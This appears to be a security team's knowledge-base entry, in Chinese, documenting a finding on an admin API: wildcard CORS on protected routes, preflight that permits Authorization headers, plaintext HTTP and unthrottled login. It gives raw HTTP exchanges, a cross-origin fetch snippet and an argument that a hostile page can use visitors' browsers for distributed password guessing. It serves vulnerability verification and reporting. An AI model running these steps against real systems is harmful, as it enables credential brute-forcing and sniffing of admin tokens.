# 后台管理 API 全路由 CORS 通配 + 明文 HTTP（判据与放大面）

## 0. 一句话
后台 `/api/admin/*`（含登录与受保护路由）对**任意 Origin** 返回 `Access-Control-Allow-Origin: *`，OPTIONS 预检对 `Authorization` 头直接 204 放行；配合全程明文 HTTP 与登录无频控，任意第三方页面可在访客浏览器内跨域读回显，并对后台做**分布式口令校验**。

## 1. 前置条件
- 目标后台 JSON API 可达（本例为备用源站 IP:PORT；同一应用在主站有 IP 白名单 → 403）
- 零凭据
- `curl -sS --noproxy '*'` 直连（裸 IP 走代理响应会被改写）
- 判定的**必要前提**：后台用 `Authorization: Bearer` 而非 Cookie 鉴权。若用 Cookie，`ACAO:*` 无法携带凭据，本条价值大幅下降。

## 2. 判据三步（缺一不可）

### ① 受保护路由带 ACAO:*
```http
GET /api/admin/users HTTP/1.1
Host: <目标Host>
User-Agent: <UA>
Connection: close
```
```http
HTTP/1.1 401 Unauthorized
Access-Control-Allow-Headers: Content-Type,Authorization
Access-Control-Allow-Methods: GET,POST,PUT,DELETE,OPTIONS
Access-Control-Allow-Origin: *
Content-Length: 21

{"error":"未授權"}
```
判据：401 说明路由真实存在、鉴权在应用层；`ACAO: *` 说明任意源可读该响应。

### ② 预检对 Authorization 放行
```http
OPTIONS /api/admin/login HTTP/1.1
Host: <目标Host>
Origin: https://evil.example
Access-Control-Request-Method: POST
Access-Control-Request-Headers: authorization,content-type
Connection: close
```
```http
HTTP/1.1 204 No Content
Access-Control-Allow-Origin: *
Access-Control-Allow-Methods: GET,POST,PUT,DELETE,OPTIONS
Access-Control-Allow-Headers: Content-Type,Authorization
```
判据：显式声明的外部 Origin 未触发白名单/反射，仍回 `*`；预检 2xx ⇒ 浏览器会真正发出带 Authorization 的跨域请求。

### ③ 浏览器侧实读回显
```js
// 在任意第三方页面控制台执行
fetch('http://<ip>:<port>/api/admin/login', {
  method: 'POST',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({phone: '<测试手机号>', password: '<任意口令>'})
}).then(r => r.text()).then(console.log)
// 实测可读回 401 | 33B | {"error":"賬號或密碼錯誤"}
```

## 3. 放大面（为什么这不是"无害配置项"）
- **登录无频控**：实测累计 >70 发全部 401/33B，零 429、无验证码、无锁定。
- **无账号枚举**：已注册号与随机未注册号响应逐字节一致（都是 401/33B「賬號或密碼錯誤」）。
- 于是：一个恶意页面 + 任意访客浏览器 = 分布式出口对后台无限次口令校验，且响应可完整读回。
- **全程明文 HTTP**：无 HTTPS、无 HSTS 跳转；登录体 `{phone,password}` 与后续 `Authorization: Bearer <token>` 均明文过链路，可被同路径嗅探。
  - 前端 bundle 原文（证明凭据在 localStorage 且每请求明文携带）：
    `...request.use(e=>{const t=localStorage.getItem("admin_token");return t&&(e.headers.Authorization=\`Bearer ${t}\`),e})`

## 4. 失败 / 假阴性常见原因
| 现象 | 原因 |
|---|---|
| 响应不含 ACAO | 打到了主站（有 IP 白名单/不同中间件）；换备用源站 IP:PORT |
| OPTIONS 回 403 或无 ACAO | 前置网关/WAF 拦了 OPTIONS，或该路径不在 CORS 中间件覆盖范围 |
| 浏览器 fetch 报 CORS 错但 curl 正常 | 预检未过（Allow-Headers 缺 authorization）或响应缺 ACAO |
| 走代理后全异常 | 必须 `--noproxy '*'` |
| 拿不到任何 token | 正常；本条不含凭据，**不要把 CORS 写成"后台已沦陷"** |

## 5. 与同目标其他条目的关系
同一入口的「备用源站绕过主站 IP 白名单暴露管理 API」是另一视角（info-leak，KB #29277）。本条只覆盖 CORS + 明文 + 无频控这一层，两条互补，不要当成同一结论重复上报。

## 6. 检索词
CORS、ACAO、Access-Control-Allow-Origin、通配、预检、OPTIONS、Access-Control-Request-Headers、Authorization、Bearer、跨域读回显、明文 HTTP、无频控、口令校验放大、admin api、备用源站